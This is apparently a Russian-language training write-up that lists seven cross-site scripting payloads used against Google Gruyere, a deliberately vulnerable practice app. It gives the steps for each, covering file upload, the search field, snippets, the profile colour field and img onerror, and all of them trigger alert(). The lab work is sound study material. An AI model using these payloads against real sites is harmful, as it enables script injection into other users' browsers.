# Payloads для gruyere

_Пример оформления работы_

## Payload 1: Stored XSS через загрузку HTML файла
Перешел в раздел "New Snippet"

Выбрал опцию "Upload a file"

Создал на компьютере файл xss.html со следующим содержимым:

```html
    <script>alert(document.domain)</script>
```
Загрузил файл на сервер

Получил ссылку: https://google-gruyere.appspot.com/478456010545106531465111387894953290606/snippets/1.html

## Payload 2: Reflected XSS через поиск
Нашел поле поиска вверху страницы

Ввел следующий payload: "><script>alert(1)</script>

Нажал кнопку Search

Увидел, что страница отобразила результаты поиска и сразу же показала alert с цифрой 1


## Payload 3: XSS через атрибут href

Создал сниппет с содержимым: <a href="javascript:alert(1)">кликни меня</a>

Сохранил сниппет

Перешел на страницу сниппета и кликнул на ссылку

## Payload 4: Reflected XSS через AJAX


Создал URL: https://google-gruyere.appspot.com/123456789012/feed.gtl?uid=<script>alert(1)</script>

Перешел по этому URL


## Payload 5: Stored XSS через цвет в профиле

Перешел в свой профиль

В поле "Color" ввел: red' onload='alert(1)' onmouseover='alert(2)

Сохранил профиль

Обновил страницу профиля


## Payload 6: Stored XSS через сниппет (регистрозависимость)

Создал новый сниппет с содержимым: <a ONMOUSEOVER="alert(1)" href="#">наведи на меня</a>

Сохранил сниппет

Перешел на страницу сниппета

## Payload 7: XSS через тег <img>

Создал сниппет с содержимым: <img src="x" onerror="alert(1)">

Сохранил сниппет.
...
